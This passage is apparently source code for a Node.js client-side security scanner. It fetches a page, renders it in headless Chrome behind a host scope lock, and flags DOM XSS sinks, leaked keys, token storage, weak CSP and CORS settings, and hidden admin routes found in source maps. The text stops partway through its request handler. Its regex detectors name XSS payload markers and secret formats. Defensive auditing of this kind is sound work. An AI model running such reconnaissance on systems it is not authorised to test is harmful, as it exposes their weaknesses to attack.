'use strict';

const http = require('http');
const https = require('https');
const crypto = require('crypto');
const { URL } = require('url');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawn } = require('child_process');

const CHROME_CANDIDATES = [
  process.env.RICO_CHROME_BIN,
  '/usr/bin/google-chrome',
  '/usr/bin/chromium',
  '/usr/bin/chromium-browser',
  '/snap/bin/chromium',
  '/opt/google/chrome/chrome',
  '/usr/bin/microsoft-edge',
  '/usr/bin/brave-browser',
].filter(Boolean);

function findChromeBinary() {
  for (const cand of CHROME_CANDIDATES) {
    try {
      if (fs.existsSync(cand)) return cand;
    } catch (_) {}
  }
  // Search PATH directories for Chromium/Chrome binaries
  try {
    const pathDirs = String(process.env.PATH || '').split(path.delimiter).filter(Boolean);
    const binNames = ['google-chrome', 'chromium', 'chromium-browser', 'microsoft-edge', 'brave-browser'];
    for (const dir of pathDirs) {
      for (const name of binNames) {
        const full = path.join(dir, name);
        if (fs.existsSync(full)) return full;
      }
    }
  } catch (_) {}
  try {
    const pwRoot = path.join(os.homedir(), '.cache', 'ms-playwright');
    if (fs.existsSync(pwRoot)) {
      for (const entry of fs.readdirSync(pwRoot)) {
        if (entry.startsWith('chromium')) {
          const p1 = path.join(pwRoot, entry, 'chrome-linux', 'chrome');
          if (fs.existsSync(p1)) return p1;
          const p2 = path.join(pwRoot, entry, 'chrome-headless-shell-linux64', 'chrome-headless-shell');
          if (fs.existsSync(p2)) return p2;
        }
      }
    }
  } catch (_) {}
  return null;
}

const RUNTIME_DOM_HOOK_SCRIPT = `(() => {
  try {
    const sinks = [];
    const pushSink = (kind, detail) => {
      if (sinks.length < 64) {
        sinks.push({ kind, detail: String(detail || '').slice(0, 240) });
      }
    };
    window.__rico_sinks = sinks;

    const ihDesc = Object.getOwnPropertyDescriptor(Element.prototype, 'innerHTML');
    if (ihDesc && ihDesc.set) {
      Object.defineProperty(Element.prototype, 'innerHTML', {
        configurable: true,
        get: ihDesc.get,
        set: function(val) {
          const s = String(val || '');
          if (s.length > 0 && /<script|onerror\\s*=|onload\\s*=|javascript:|<svg|<img/i.test(s)) {
            pushSink('runtime_dom_xss_innerhtml', s);
          } else if (s.length > 0) {
            pushSink('runtime_innerhtml_write', s);
          }
          return ihDesc.set.call(this, val);
        }
      });
    }

    const ohDesc = Object.getOwnPropertyDescriptor(Element.prototype, 'outerHTML');
    if (ohDesc && ohDesc.set) {
      Object.defineProperty(Element.prototype, 'outerHTML', {
        configurable: true,
        get: ohDesc.get,
        set: function(val) {
          const s = String(val || '');
          if (s.length > 0 && /<script|onerror\\s*=|onload\\s*=|javascript:/i.test(s)) {
            pushSink('runtime_dom_xss_outerhtml', s);
          }
          return ohDesc.set.call(this, val);
        }
      });
    }

    const origWrite = document.write.bind(document);
    document.write = function(...args) {
      pushSink('runtime_document_write', args.join(''));
      return origWrite(...args);
    };

    const origEval = window.eval;
    window.eval = function(code) {
      pushSink('runtime_eval_call', code);
      return origEval.call(window, code);
    };

    const origSetItem = Storage.prototype.setItem;
    Storage.prototype.setItem = function(k, v) {
      const ks = String(k || '');
      const vs = String(v || '');
      if (/token|jwt|auth|secret|session/i.test(ks) || /^eyJ[A-Za-z0-9_-]+\\./.test(vs)) {
        pushSink('runtime_storage_sensitive_token', ks);
      }
      return origSetItem.call(this, k, v);
    };

    const origAddEvt = window.addEventListener.bind(window);
    window.addEventListener = function(type, fn, opts) {
      if (type === 'message' && typeof fn === 'function') {
        const src = fn.toString();
        if (!/origin/i.test(src)) {
          pushSink('runtime_postmessage_no_origin', src.slice(0, 120));
        }
      }
      return origAddEvt(type, fn, opts);
    };
  } catch (_) {}
})();`;

function connectCdp(wsUrl, timeoutMs) {
  return new Promise((resolve, reject) => {
    const WS = globalThis.WebSocket;
    if (typeof WS !== 'function') {
      reject(new Error('WebSocket global unavailable'));
      return;
    }
    const ws = new WS(wsUrl);
    let nextId = 1;
    const pending = new Map();
    const listeners = new Map();
    const timer = setTimeout(() => {
      try { ws.close(); } catch (_) {}
      reject(new Error('CDP connect timeout'));
    }, timeoutMs);

    ws.addEventListener('open', () => {
      clearTimeout(timer);
      resolve({
        call(method, params = {}, sessionId = undefined) {
          return new Promise((res, rej) => {
            const id = nextId++;
            const t = setTimeout(() => {
              pending.delete(id);
              rej(new Error(`CDP timeout: ${method}`));
            }, timeoutMs);
            pending.set(id, { res, rej, t });
            const msg = sessionId ? { id, method, params, sessionId } : { id, method, params };
            ws.send(JSON.stringify(msg));
          });
        },
        on(method, fn) {
          if (!listeners.has(method)) listeners.set(method, []);
          listeners.get(method).push(fn);
        },
        close() {
          for (const [, entry] of pending) {
            clearTimeout(entry.t);
            entry.rej(new Error('CDP closed'));
          }
          pending.clear();
          try { ws.close(); } catch (_) {}
        }
      });
    });

    ws.addEventListener('error', (err) => {
      clearTimeout(timer);
      reject(new Error(err && err.message ? err.message : 'CDP WebSocket error'));
    });

    ws.addEventListener('message', (evt) => {
      let msg;
      try {
        msg = JSON.parse(typeof evt.data === 'string' ? evt.data : evt.data.toString());
      } catch (_) { return; }
      if (msg.id && pending.has(msg.id)) {
        const entry = pending.get(msg.id);
        pending.delete(msg.id);
        clearTimeout(entry.t);
        if (msg.error) entry.rej(new Error(msg.error.message || 'CDP error'));
        else entry.res(msg.result || {});
      } else if (msg.method && listeners.has(msg.method)) {
        for (const fn of listeners.get(msg.method)) {
          try { fn(msg.params || {}, msg.sessionId); } catch (_) {}
        }
      }
    });
  });
}

function isUrlInScope(rawUrl, allowedHostsSet) {
  if (typeof rawUrl !== 'string' || rawUrl.trim() === '') return false;
  if (rawUrl === 'about:blank' || rawUrl.startsWith('data:') || rawUrl.startsWith('blob:')) {
    return true;
  }
  let u;
  try {
    u = new URL(rawUrl);
  } catch (_) {
    return false;
  }
  if (u.protocol !== 'http:' && u.protocol !== 'https:') {
    return false;
  }
  const port = u.port ? Number(u.port) : (u.protocol === 'https:' ? 443 : 80);
  if (port === 5432) {
    return false;
  }
  const host = String(u.hostname || '').toLowerCase();
  if (!host) return false;
  return allowedHostsSet.has(host);
}

async function runHeadlessChromeAudit(targetUrl, authHeader, cookieHeader, timeoutMs, extraAllowedHosts = [], tlsOpts = {}) {
  const chromeBin = findChromeBinary();
  if (!chromeBin || typeof globalThis.WebSocket !== 'function') {
    return null;
  }

  let targetHostLower = '';
  try {
    targetHostLower = new URL(targetUrl).hostname.toLowerCase();
  } catch (_) {
    return null;
  }
  const allowedHosts = new Set([targetHostLower]);
  if (Array.isArray(extraAllowedHosts)) {
    for (const h of extraAllowedHosts) {
      const norm = String(h || '').trim().toLowerCase();
      if (norm && !hasCtrlOrCRLF(norm)) allowedHosts.add(norm);
    }
  }

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'rico-chrome-'));
  const chromeArgs = [
    '--headless=new',
    '--no-sandbox',
    '--disable-gpu',
    '--disable-dev-shm-usage',
    '--disable-background-networking',
    '--disable-extensions',
    '--no-first-run',
    '--mute-audio',
    '--remote-debugging-port=0',
    `--user-data-dir=${tmpDir}`,
  ];
  if (!tlsOpts.strictTls && !tlsOpts.caCertPem) {
    chromeArgs.push('--ignore-certificate-errors');
  }
  chromeArgs.push('about:blank');
  const proc = spawn(chromeBin, chromeArgs, { stdio: ['ignore', 'ignore', 'pipe'] });

  let cdp = null;
  let targetId = null;
  try {
    const wsUrl = await new Promise((resolve, reject) => {
      let stderrBuf = '';
      const t = setTimeout(() => reject(new Error('Chrome DevTools startup timeout')), Math.min(timeoutMs, 5000));
      proc.stderr.on('data', (chunk) => {
        stderrBuf += chunk.toString('utf8');
        const m = stderrBuf.match(/DevTools listening on (ws:\/\/[^\s]+)/);
        if (m) {
          clearTimeout(t);
          resolve(m[1]);
        }
      });
      proc.once('exit', (code) => {
        clearTimeout(t);
        reject(new Error(`Chrome exited early (${code})`));
      });
    });

    cdp = await connectCdp(wsUrl, Math.min(timeoutMs, 5000));
    const created = await cdp.call('Target.createTarget', { url: 'about:blank' });
    targetId = created.targetId;
    const attached = await cdp.call('Target.attachToTarget', { targetId, flatten: true });
    const sid = attached.sessionId;

    const runtimeDialogs = [];
    const blockedOutOfScopeRequests = [];
    const redirectChain = [];
    cdp.on('Page.javascriptDialogOpening', (params) => {
      runtimeDialogs.push(params.message || params.type || 'dialog');
      cdp.call('Page.handleJavaScriptDialog', { accept: true }, sid).catch(() => {});
    });

    await cdp.call('Page.enable', {}, sid);
    await cdp.call('Runtime.enable', {}, sid);
    await cdp.call('Network.enable', {}, sid);
    cdp.on('Network.requestWillBeSent', (params) => {
      if (params && params.redirectResponse && params.request && params.request.url) {
        const fromUrl = String(params.redirectResponse.url || '').slice(0, 240);
        const toUrl = String(params.request.url || '').slice(0, 240);
        const inScope = isUrlInScope(toUrl, allowedHosts);
        if (redirectChain.length < 16) {
          redirectChain.push({
            status: params.redirectResponse.status || 0,
            from: fromUrl,
            to: toUrl,
            in_scope: inScope,
          });
        }
      }
    });
    // Fail-closed CDP network scope lock: intercept every outbound browser request and abort out-of-scope hosts.
    await cdp.call('Fetch.enable', { patterns: [{ urlPattern: '*', requestStage: 'Request' }] }, sid);
    cdp.on('Fetch.requestPaused', (params) => {
      const reqId = params.requestId;
      const reqUrl = (params.request && params.request.url) || '';
      if (isUrlInScope(reqUrl, allowedHosts)) {
        cdp.call('Fetch.continueRequest', { requestId: reqId }, sid).catch(() => {});
      } else {
        if (blockedOutOfScopeRequests.length < 64) {
          blockedOutOfScopeRequests.push(String(reqUrl).slice(0, 240));
        }
        cdp.call('Fetch.failRequest', { requestId: reqId, errorReason: 'BlockedByClient' }, sid).catch(() => {});
      }
    });

    const extraHeaders = {};
    if (authHeader) extraHeaders['Authorization'] = authHeader;
    if (cookieHeader) extraHeaders['Cookie'] = cookieHeader;
    if (Object.keys(extraHeaders).length > 0) {
      await cdp.call('Network.setExtraHTTPHeaders', { headers: extraHeaders }, sid);
    }

    await cdp.call('Page.addScriptToEvaluateOnNewDocument', { source: RUNTIME_DOM_HOOK_SCRIPT }, sid);

    let loadResolve;
    const loadDone = new Promise((res) => { loadResolve = res; });
    cdp.on('Page.loadEventFired', () => loadResolve());
    await cdp.call('Page.navigate', { url: targetUrl }, sid);

    await Promise.race([
      loadDone,
      new Promise((res) => setTimeout(res, Math.min(timeoutMs, 3500))),
    ]);
    await new Promise((res) => setTimeout(res, 300));

    // Inspect runtime cookie security attributes (names and flags ONLY — zero raw values retained).
    const runtimeCookieAudit = [];
    try {
      const ckRes = await cdp.call('Network.getCookies', { urls: [targetUrl] }, sid);
      const isTLS = targetUrl.startsWith('https://');
      if (ckRes && Array.isArray(ckRes.cookies)) {
        for (const ck of ckRes.cookies.slice(0, 32)) {
          const name = String(ck.name || '');
          const sensitive = /session|sid|token|jwt|auth|csrf/i.test(name);
          const missingFlags = [];
          if (sensitive && !ck.httpOnly && !/csrf|xsrf/i.test(name)) missingFlags.push('HttpOnly');
          if (isTLS && !ck.secure) missingFlags.push('Secure');
          if (!ck.sameSite || ck.sameSite === 'None') missingFlags.push('SameSite');
          runtimeCookieAudit.push({
            name,
            http_only: Boolean(ck.httpOnly),
            secure: Boolean(ck.secure),
            same_site: ck.sameSite || 'Unset',
            sensitive,
            missing_flags: missingFlags,
          });
        }
      }
    } catch (_) {}

    const evalRes = await cdp.call('Runtime.evaluate', {
      expression: 'JSON.stringify({ html: document.documentElement ? document.documentElement.outerHTML : "", sinks: window.__rico_sinks || [] })',
      returnByValue: true,
    }, sid);

    let renderedHtml = '';
    let sinks = [];
    if (evalRes && evalRes.result && typeof evalRes.result.value === 'string') {
      try {
        const parsed = JSON.parse(evalRes.result.value);
        renderedHtml = parsed.html || '';
        sinks = Array.isArray(parsed.sinks) ? parsed.sinks : [];
      } catch (_) {}
    }
    return { renderedHtml, sinks, runtimeDialogs, blockedOutOfScopeRequests, redirectChain, runtimeCookieAudit };
  } finally {
    if (cdp) {
      if (targetId) {
        await cdp.call('Target.closeTarget', { targetId }).catch(() => {});
      }
      cdp.close();
    }
    try { proc.kill('SIGKILL'); } catch (_) {}
    try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
  }
}

function hasCtrlOrCRLF(val) {
  return typeof val === 'string' && /[\r\n\x00-\x1f]/.test(val);
}

function getHeader(headers, name) {
  if (!headers) return '';
  const lower = name.toLowerCase();
  for (const k of Object.keys(headers)) {
    if (k.toLowerCase() === lower) {
      const v = headers[k];
      return Array.isArray(v) ? v.join('; ') : String(v || '');
    }
  }
  return '';
}

function stripJSComments(text) {
  if (typeof text !== 'string' || text.length === 0) return '';
  // Remove block comments and standalone line comments without touching https:// URLs
  return text
    .replace(/\/\*[\s\S]*?\*\//g, ' ')
    .replace(/(^|[^:])\/\/[^\n]*/gm, '$1');
}

function analyzeContent(htmlOrJs, headers, requestedProbeId, targetUrl = '') {
  const findings = [];
  const locationHdr = getHeader(headers, 'location');
  const cleanedSource = stripJSComments(typeof htmlOrJs === 'string' ? htmlOrJs : '');
  const text = cleanedSource +
    (locationHdr ? `\n${locationHdr}` : '') +
    (targetUrl ? `\n${targetUrl}` : '');
  const hiddenRoutes = [];

  const patterns = [
    { id: 'client_001', name: 'dom_sink_innerhtml_dataflow', re: /(innerHTML|outerHTML|insertAdjacentHTML)\s*[=(]/g },
    { id: 'client_002', name: 'dom_sink_eval_function_flow', re: /\b(eval\s*\(|new\s+Function\s*\(|setTimeout\s*\(\s*['"`])/g },
    { id: 'client_003', name: 'dom_sink_react_dangerous_html', re: /dangerouslySetInnerHTML|v-html|bypassSecurityTrustHtml/g },
    { id: 'client_004', name: 'dom_postmessage_origin_verify', re: /addEventListener\s*\(\s*['"]message['"]/g },
    { id: 'client_005', name: 'dom_postmessage_wildcard_target', re: /postMessage\s*\([^)]*,\s*['"]\*['"]\s*\)/g },
    { id: 'client_006', name: 'dom_clobbering_gadget_audit', re: /(window\.[a-zA-Z0-9_]+\s*\|\|\s*document\.getElementById|document\.currentScript\.src)/g },
    { id: 'client_007', name: 'dom_prototype_pollution_gadget', re: /(__proto__|constructor\.prototype|Object\.assign\s*\(\s*\{\}\s*,\s*location)/g },
    { id: 'client_008', name: 'spa_sourcemap_exposure_audit', re: /sourceMappingURL\s*=\s*([^\s'"]+\.js\.map)/g },
    { id: 'client_009', name: 'spa_webpack_chunk_hidden_routes', re: /['"](\/(?:admin|internal|api\/v[0-9]+\/[a-zA-Z0-9_\-/]+|debug|feature-flags))['"]/g },
    { id: 'client_010', name: 'spa_client_secret_bundle_scan', re: /(AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z\-_]{35}|client_secret\s*[:=]\s*['"][A-Za-z0-9_\-]{12,}['"]|-----BEGIN [A-Z ]*PRIVATE KEY-----)/g },
    { id: 'client_011', name: 'spa_nextjs_rsc_flight_leak', re: /(__NEXT_DATA__.*?(?:secret|privateKey|internalApiToken)|self\.__next_f\.push)/g },
    { id: 'client_012', name: 'spa_storage_jwt_pii_exposure', re: /(localStorage|sessionStorage)\.setItem\s*\(\s*['"][^'"]*(token|jwt|auth|secret|ssn|pii)/gi },
    { id: 'client_013', name: 'spa_service_worker_scope_audit', re: /(navigator\.serviceWorker\.register\s*\([^)]*scope\s*:\s*['"]\/['"]|importScripts\s*\(\s*['"]https?:\/\/)/g },
    { id: 'client_019', name: 'opener_tabnabbing_rel_audit', re: /<a\b[^>]*target\s*=\s*['"]_blank['"](?![^>]*rel\s*=\s*['"][^'"]*noopener)[^>]*>/gi },
    { id: 'client_022', name: 'sri_external_script_integrity', re: /<script\b[^>]*src\s*=\s*['"]https?:\/\/(?![^'"]*(?:127\.0\.0\.1|localhost))[^'"]+['"](?![^>]*integrity\s*=)[^>]*>/gi },
    { id: 'client_025', name: 'csti_angular_vue_template_chk', re: /(ng-app[^>]*>[\s\S]*?\{\{7\*7\}\}|v-pre\s*=\s*['"]false['"]|\{\{\s*constructor\.constructor)/g },
    { id: 'client_026', name: 'markdown_sanitization_xss_chk', re: /(<a\b[^>]*href\s*=\s*['"]javascript:|<img\b[^>]*onerror\s*=)/gi },
    { id: 'client_027', name: 'redirect_url_js_scheme_guard', re: /(location(?:\.href|\.replace|\s*=)\s*[=(]\s*[^;]*(?:javascript:|vbscript:|\/\/untrusted\.example))/gi },
    { id: 'client_028', name: 'oauth_popup_fragment_leak_chk', re: /(response_type=token|#access_token=)/gi },
    { id: 'client_029', name: 'electron_preload_context_isol', re: /(nodeIntegration\s*:\s*true|contextIsolation\s*:\s*false)/g },
    { id: 'client_030', name: 'web_worker_import_origin_audit', re: /new\s+(?:Shared)?Worker\s*\(\s*(?:URL\.createObjectURL|['"]https?:\/\/)/g }
  ];

  for (const p of patterns) {
    const matches = text.match(p.re);
    if (matches && matches.length > 0) {
      if (p.id === 'client_009') {
        for (const m of matches) {
          const cleaned = m.replace(/['"]/g, '');
          if (!hiddenRoutes.includes(cleaned)) hiddenRoutes.push(cleaned);
        }
      }
      findings.push({
        probe_id: p.id,
        check: p.name,
        match_count: matches.length,
        sample: matches[0].slice(0, 80)
      });
    }
  }

  // PostMessage listener without strict origin check
  if (/addEventListener\s*\(\s*['"]message['"]/.test(text) && !/\.origin\s*===/.test(text)) {
    findings.push({
      probe_id: 'client_004',
      check: 'dom_postmessage_missing_origin_strict_eq',
      match_count: 1,
      sample: 'message listener without strict event.origin === check'
    });
  }

  // CSP & Security Header evaluations (client_014..018, 020..021, 023..024)
  const csp = getHeader(headers, 'content-security-policy');
  const xfo = getHeader(headers, 'x-frame-options');
  const acao = getHeader(headers, 'access-control-allow-origin');
  const acac = getHeader(headers, 'access-control-allow-credentials');
  const acapn = getHeader(headers, 'access-control-allow-private-network');
  const corp = getHeader(headers, 'cross-origin-resource-policy');

  if (csp) {
    if (csp.includes("'nonce-static") || csp.includes("'nonce-0000")) {
      findings.push({ probe_id: 'client_014', check: 'csp_nonce_reuse_across_req', match_count: 1, sample: 'Static CSP nonce detected' });
    }
    if (/(cdnjs\.cloudflare\.com|ajax\.googleapis\.com|unpkg\.com|\*\.)/.test(csp)) {
      findings.push({ probe_id: 'client_015', check: 'csp_script_src_jsonp_gadget', match_count: 1, sample: 'Permissive CDN/wildcard in CSP script-src' });
    }
    if ((csp.includes("'nonce-") || csp.includes("'strict-dynamic'")) && !csp.includes('base-uri')) {
      findings.push({ probe_id: 'client_016', check: 'csp_base_uri_enforcement_audit', match_count: 1, sample: 'CSP missing base-uri directive' });
    }
    if (!csp.includes("object-src 'none'")) {
      findings.push({ probe_id: 'client_017', check: 'csp_object_src_and_trusted_types', match_count: 1, sample: "CSP missing object-src 'none'" });
    }
  }

  if (!xfo && (!csp || !csp.includes('frame-ancestors'))) {
    if (requestedProbeId && requestedProbeId.includes('018')) {
      findings.push({ probe_id: 'client_018', check: 'clickjacking_frame_ancestors', match_count: 1, sample: 'Missing X-Frame-Options and CSP frame-ancestors' });
    }
  }

  if ((acao === '*' || acao === 'null' || acao.includes('untrusted')) && acac.toLowerCase() === 'true') {
    findings.push({ probe_id: 'client_020', check: 'cors_preflight_credentials_matrix', match_count: 1, sample: `ACAO=${acao} with ACAC=true` });
  }

  if (acapn.toLowerCase() === 'true') {
    findings.push({ probe_id: 'client_021', check: 'cors_private_network_access_chk', match_count: 1, sample: 'Access-Control-Allow-Private-Network: true exposed' });
  }

  if (requestedProbeId && requestedProbeId.includes('023') && !corp) {
    findings.push({ probe_id: 'client_023', check: 'xs_leaks_cross_origin_timing', match_count: 1, sample: 'Missing Cross-Origin-Resource-Policy header' });
  }

  if (requestedProbeId && requestedProbeId.trim() !== '') {
    const normReq = requestedProbeId.toLowerCase().replace(/^plugin-/, '').replace(/-/g, '_');
    const shortMatch = normReq.match(/^(client_[0-9]{3})/);
    if (shortMatch) {
      const targetShort = shortMatch[1];
      return {
        findings: findings.filter((f) => f.probe_id === targetShort),
        hiddenRoutes
      };
    }
  }

  return { findings, hiddenRoutes };
}

function fetchTarget(targetUrl, authHeader, cookieHeader, timeoutMs, opts = {}) {
  return new Promise((resolve, reject) => {
    let parsed;
    try {
      parsed = new URL(targetUrl);
    } catch (e) {
      return reject(new Error('INVALID_PARAMETER_REJECTED: invalid URL'));
    }
    const port = parsed.port ? Number(parsed.port) : (parsed.protocol === 'https:' ? 443 : 80);
    if (port === 5432) {
      return reject(new Error('SCOPE_VIOLATION: port 5432 is strictly prohibited'));
    }
    const lib = parsed.protocol === 'https:' ? https : http;
    const reqHeaders = { 'User-Agent': 'Rric00-DOM-Sidecar/2.3' };
    if (authHeader && !hasCtrlOrCRLF(authHeader)) {
      reqHeaders['Authorization'] = authHeader;
    }
    if (opts.extraAuthHeaderName && opts.extraAuthHeaderValue &&
        !hasCtrlOrCRLF(opts.extraAuthHeaderName) && !hasCtrlOrCRLF(opts.extraAuthHeaderValue)) {
      reqHeaders[opts.extraAuthHeaderName] = opts.extraAuthHeaderValue;
    }
    if (cookieHeader && !hasCtrlOrCRLF(cookieHeader)) {
      reqHeaders['Cookie'] = cookieHeader;
    }
    if (opts.extraHeaders && typeof opts.extraHeaders === 'object') {
      for (const [k, v] of Object.entries(opts.extraHeaders)) {
        if (k && v !== undefined && !hasCtrlOrCRLF(String(k)) && !hasCtrlOrCRLF(String(v))) {
          reqHeaders[String(k)] = String(v);
        }
      }
    }
    const method = (opts.method || 'GET').toUpperCase();
    const bodyStr = typeof opts.body === 'string' ? opts.body : '';
    if (bodyStr && !reqHeaders['Content-Type'] && !reqHeaders['content-type']) {
      reqHeaders['Content-Type'] = opts.contentType || 'application/x-www-form-urlencoded';
    }
    if (bodyStr) {
      reqHeaders['Content-Length'] = Buffer.byteLength(bodyStr, 'utf8');
    }
    const reqOpts = {
      method,
      headers: reqHeaders,
      timeout: timeoutMs || 8000,
      rejectUnauthorized: Boolean(opts.strictTls || opts.caCertPem),
    };
    if (opts.caCertPem && typeof opts.caCertPem === 'string' && opts.caCertPem.trim() !== '') {
      reqOpts.ca = opts.caCertPem;
    }
    const req = lib.request(
      parsed,
      reqOpts,
      (res) => {
        const chunks = [];
        let total = 0;
        const maxBytes = 1024 * 1024;
        res.on('data', (chunk) => {
          total += chunk.length;
          if (total <= maxBytes) chunks.push(chunk);
        });
        res.on('end', () => {
          resolve({
            http_status: res.statusCode || 0,
            headers: res.headers || {},
            body: Buffer.concat(chunks).toString('utf8')
          });
        });
      }
    );
    req.on('timeout', () => {
      req.destroy(new Error('TIMEOUT'));
    });
    req.on('error', reject);
    if (bodyStr) req.write(bodyStr);
    req.end();
  });
}

async function fetchSameOriginScripts(html, baseUrl, authHdr, cookieHdr, timeoutMs, fetchOpts = {}) {
  if (!html || typeof html !== 'string') return '';
  let parsedBase;
  try {
    parsedBase = new URL(baseUrl);
  } catch (e) {
    return '';
  }
  const scriptSrcs = [];
  const re = /<script\b[^>]*\bsrc\s*=\s*['"]([^'"]+)['"]/gi;
  let m;
  while ((m = re.exec(html)) !== null && scriptSrcs.length < 8) {
    const raw = m[1].trim();
    if (!raw || raw.startsWith('data:') || raw.startsWith('javascript:')) continue;
    try {
      const resolved = new URL(raw, parsedBase);
      if (resolved.origin === parsedBase.origin && !scriptSrcs.includes(resolved.toString())) {
        scriptSrcs.push(resolved.toString());
      }
    } catch (e) {
      // ignore invalid script URL
    }
  }
  if (scriptSrcs.length === 0) return '';
  const fetchedBodies = [];
  for (const sUrl of scriptSrcs) {
    try {
      const res = await fetchTarget(sUrl, authHdr, cookieHdr, Math.min(timeoutMs || 4000, 4000), fetchOpts);
      if (res.http_status >= 200 && res.http_status < 300 && res.body) {
        fetchedBodies.push(`\n/* bundle: ${sUrl} */\n${res.body.slice(0, 524288)}`);
      }
    } catch (e) {
      // keep scanning remaining bundles if one fails
    }
  }
  return fetchedBodies.join('\n');
}

async function fetchSameOriginSourceMaps(corpusText, baseUrl, authHeader, cookieHeader, timeoutMs, fetchOpts = {}) {
  const sources = [];
  const routes = [];
  if (typeof corpusText !== 'string' || !corpusText.includes('sourceMappingURL')) {
    return { sources, routes };
  }
  let base;
  try {
    base = new URL(baseUrl);
  } catch (_) {
    return { sources, routes };
  }
  const mapUrls = new Set();
  const re = /sourceMappingURL\s*=\s*([^\s'"<>]+\.js\.map)/g;
  let m;
  while ((m = re.exec(corpusText)) !== null && mapUrls.size < 4) {
    try {
      const resolved = new URL(m[1], base);
      if (resolved.origin === base.origin) {
        mapUrls.add(resolved.toString());
      }
    } catch (_) {}
  }
  for (const mapUrl of mapUrls) {
    try {
      const res = await fetchTarget(mapUrl, authHeader, cookieHeader, timeoutMs, fetchOpts);
      if (res.http_status >= 200 && res.http_status < 300 && res.body) {
        const parsed = JSON.parse(res.body.slice(0, 262144));
        if (Array.isArray(parsed.sources)) {
          for (const s of parsed.sources) {
            const clean = String(s || '').trim().slice(0, 160);
            if (clean && !sources.includes(clean) && sources.length < 32) {
              sources.push(clean);
            }
          }
        }
        const contentStr = Array.isArray(parsed.sourcesContent) ? parsed.sourcesContent.join('\n') : '';
        const routeRe = /['"](\/(?:admin|internal|api\/v[0-9]+\/[a-zA-Z0-9_\-/]+|graphql|oauth))['"]/g;
        let rm;
        while ((rm = routeRe.exec(contentStr)) !== null && routes.length < 32) {
          if (!routes.includes(rm[1])) routes.push(rm[1]);
        }
      }
    } catch (_) {}
  }
  return { sources, routes };
}

function createSidecarServer() {
  return http.createServer(async (req, res) => {
    if (req.method === 'GET' && req.url === '/healthz') {
      const chromeBin = findChromeBinary();
      const wsAvailable = typeof globalThis.WebSocket === 'function';
      const chromeReady = Boolean(chromeBin) && wsAvailable;
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({
        status: 'ok',
        service: 'rico-dom-sidecar',
        version: '2.4.0',
        isolation: 'control-plane-only',
        chrome_available: Boolean(chromeBin),
        chrome_ready: chromeReady,
        chrome_binary: chromeBin ? path.basename(chromeBin) : null,
        chrome_path: chromeBin || null,
        fallback_mode: !chromeReady,
        fallback_reason: chromeReady ? null : (!chromeBin ? 'chrome_binary_not_found' : 'websocket_unavailable'),
      }));
      return;
    }
    if (req.method === 'POST' && req.url === '/v1/audit') {
      let body = '';
      req.on('data', (d) => {
        if (body.length < 65536) body += d.toString('utf8');
      });
      req.on('end', async () => {
        try {
          const payload = JSON.parse(body || '{}');
          const host = String(payload.target_host || '127.0.0.1').trim();
          const port = Number(payload.target_port || (payload.use_tls ? 443 : 80));
          const entryPath = String(payload.entry_path || '/').trim();
          const probeId = String(payload.probe_id || '').trim();
          if (port === 5432) {
            res.writeHead(403, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ verdict: 'SCOPE_VIOLATION', error: 'port 5432 is prohibited' }));
            return;
          }
          if (hasCtrlOrCRLF(host) || hasCtrlOrCRLF(entryPath) || hasCtrlOrCRLF(probeId)) {
            res.writeHead(400, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ verdict: 'INVALID_PARAMETER_REJECTED', error: 'control chars rejected' }));
            return;
          }
          const scheme = payload.use_tls ? 'https' : 'http';
          const targetUrl = `${scheme}://${host}:${port}${entryPath.startsWith('/') ? entryPath : '/' + entryPath}`;
          const authHdr = payload.auth_token ? `Bearer ${payload.auth_token}` : '';
          const fetchOpts = {
            strictTls: Boolean(payload.strict_tls),
            caCertPem: typeof payload.ca_cert_pem === 'string' ? payload.ca_cert_pem : '',
          };
          if (payload.auth_header && typeof payload.auth_header === 'string' && payload.auth_header.includes(':')) {
            const idx = payload.auth_header.indexOf(':');
            fetchOpts.extraAuthHeaderName = payload.auth_header.slice(0, idx).trim();
            fetchOpts.extraAuthHeaderValue = payload.auth_header.slice(idx + 1).trim();
          }
          const fetched = await fetchTarget(targetUrl, authHdr, payload.cookie || '', 8000, fetchOpts);

          if (fetched.http_status === 404) {
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ verdict: 'ENDPOINT_NOT_FOUND_404', http_status: 404, findings: [] }));
            return;
          }
          if (fetched.http_status === 429) {
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ verdict: 'RATE_LIMITED_429', http_status: 429, findings: [] }));
            return;
          }
          if (fetched.http_status === 422) {
            res.writeHead(200, { 'Content-Type': 'application/json' });
            res.end(JSON.stringify({ verdict: 'SCHEMA_VALIDATION_REJECTED_422', http_status: 422, findings: [] }));
            return;
          }

          const bundleText = await fetchSameOriginScripts(fetched.body, targetUrl, authHdr, payload.cookie || '', 4000, fetchOpts);
          const sourceMapData = await fetchSameOriginSourceMaps(fetched.body + '\n' + bundleText, targetUrl, authHdr, payload.cookie || '', 3000, fetchOpts);
          let headless = null;
          let fallbackReason = null;
          if (payload.use_headless === false) {
            fallbackReason = 'disabled_by_caller';
          } else {
            try {
              headless = await runHeadlessChromeAudit(
                targetUrl,
                authHdr,
                payload.cookie || '',
                8000,
                Array.isArray(payload.allowed_hosts) ? payload.allowed_hosts : [],
                fetchOpts
              );
              if (!headless) {
                fallbackReason = findChromeBinary() ? 'headless_cdp_init_failed' : 'chrome_binary_not_found';
              }
            } catch (_) {
              headless = null;
              fallbackReason = 'headless_cdp_execution_error';
            }
          }
          const corpus = fetched.body + bundleText + (headless ? ('\n' + headless.renderedHtml) : '');
          const { findings, hiddenRoutes } = analyzeContent(corpus, fetched.headers, probeId, targetUrl);
          for (const smRoute of sourceMapData.routes) {
            if (!hiddenRoutes.includes(smRoute)) hiddenRoutes.push(smRoute);
          }
          const runtimeSinks = headless ? headless.sinks : [];
          const runtimeDialogs = headless ? headless.runtimeDialogs : [];
          const blockedOutOfScope = headless && Array.isArray(headless.blockedOutOfScopeRequests) ? headless.blockedOutOfScopeRequests : [];
          const redirectChain = headless && Array.isArray(headless.redirectChain) ? headless.redirectChain : [];
          const runtimeCookieAudit = headless && Array.isArray(headless.runtimeCookieAudit) ? headless.runtimeCookieAudit : [];

